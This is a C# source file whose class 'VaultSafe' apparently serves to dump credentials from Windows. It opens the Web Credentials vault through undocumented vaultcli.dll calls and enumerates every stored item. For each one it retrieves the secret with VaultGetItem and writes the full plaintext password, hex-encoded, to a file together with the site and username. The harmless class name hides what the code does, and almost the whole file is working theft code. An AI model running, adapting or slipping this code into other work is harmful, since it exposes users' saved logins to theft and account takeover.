using System;
using System.Runtime.InteropServices;
using System.Text;
using System.IO;
public class VaultSafe {
  [DllImport("vaultcli.dll")] static extern int VaultOpenVault(ref Guid guid, uint flags, out IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultCloseVault(ref IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultEnumerateItems(IntPtr h, int flags, out int count, out IntPtr items);
  [DllImport("vaultcli.dll", CharSet=CharSet.Unicode)] static extern int VaultGetItem(IntPtr h, ref Guid schemaId, IntPtr pResource, IntPtr pIdentity, string pszPackageSid, IntPtr hwnd, uint dwFlags, out IntPtr item);
  [DllImport("vaultcli.dll")] static extern int VaultFree(IntPtr p);
  [DllImport("advapi32.dll", CharSet=CharSet.Unicode, SetLastError=true)] static extern bool ConvertSidToStringSidW(IntPtr Sid, out IntPtr StringSid);
  [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr hMem);

  static string ReadElemStr(IntPtr e) {
    if (e == IntPtr.Zero) return "";
    IntPtr sp = Marshal.ReadIntPtr(IntPtr.Add(e, 16));
    return sp == IntPtr.Zero ? "" : (Marshal.PtrToStringUni(sp) ?? "");
  }
  static string ReadElemSid(IntPtr e, string path, int idx) {
    if (e == IntPtr.Zero) return null;
    int t = Marshal.ReadInt32(e, 8);
    IntPtr data = Marshal.ReadIntPtr(IntPtr.Add(e, 16));
    File.AppendAllText(path, "  pSidElem type=" + t + " data=" + data.ToString("x") + "\n");
    if (data == IntPtr.Zero) return null;
    byte[] raw = new byte[32];
    Marshal.Copy(data, raw, 0, 32);
    File.AppendAllText(path, "  sidDataHex=" + BitConverter.ToString(raw) + "\n");
    IntPtr ss;
    bool ok = ConvertSidToStringSidW(data, out ss);
    File.AppendAllText(path, "  ConvertSid ok=" + ok + "\n");
    if (ok) {
      string r = Marshal.PtrToStringUni(ss);
      LocalFree(ss);
      return r;
    }
    return null;
  }

  public static void Run(string path) {
    File.WriteAllText(path, "");
    Guid vg = new Guid("4BF4C442-9B8A-41A0-B380-DD4A704DDB28");
    IntPtr h;
    VaultOpenVault(ref vg, 0, out h);
    int count; IntPtr items;
    VaultEnumerateItems(h, 512, out count, out items);
    for (int i = 0; i < count; i++) {
      IntPtr cur = IntPtr.Add(items, i * 80);
      Guid schema = (Guid)Marshal.PtrToStructure(cur, typeof(Guid));
      IntPtr pRes = Marshal.ReadIntPtr(cur, 24);
      IntPtr pId = Marshal.ReadIntPtr(cur, 32);
      IntPtr pSid = Marshal.ReadIntPtr(cur, 48);
      string res = ReadElemStr(pRes);
      string idn = ReadElemStr(pId);
      File.AppendAllText(path, "ITEM " + i + " RES=" + res + " ID=" + (idn.Length > 40 ? idn.Substring(0,40) : idn) + "\n");
      string sid = ReadElemSid(pSid, path, i);
      File.AppendAllText(path, "  SIDSTR=" + (sid ?? "<null>") + "\n");
      // Also try passing pSid element pointer cast to string via Marshal.PtrToStringUni? No, pass string sid
      IntPtr pwItem;
      int hr = VaultGetItem(h, ref schema, pRes, pId, sid, IntPtr.Zero, 0, out pwItem);
      string cred = "";
      if (pwItem != IntPtr.Zero) {
        IntPtr pAuth = Marshal.ReadIntPtr(pwItem, 40);
        cred = ReadElemStr(pAuth);
        VaultFree(pwItem);
      }
      File.AppendAllText(path, "  hr=" + hr.ToString("x8") + " credLen=" + cred.Length + "\n");
      if (cred.Length > 0) {
        File.AppendAllText(path, "  FULLCRED_B64HEX=" + BitConverter.ToString(Encoding.UTF8.GetBytes(cred)).Replace("-", "") + "\n");
      }
    }
    VaultCloseVault(ref h);
  }
}
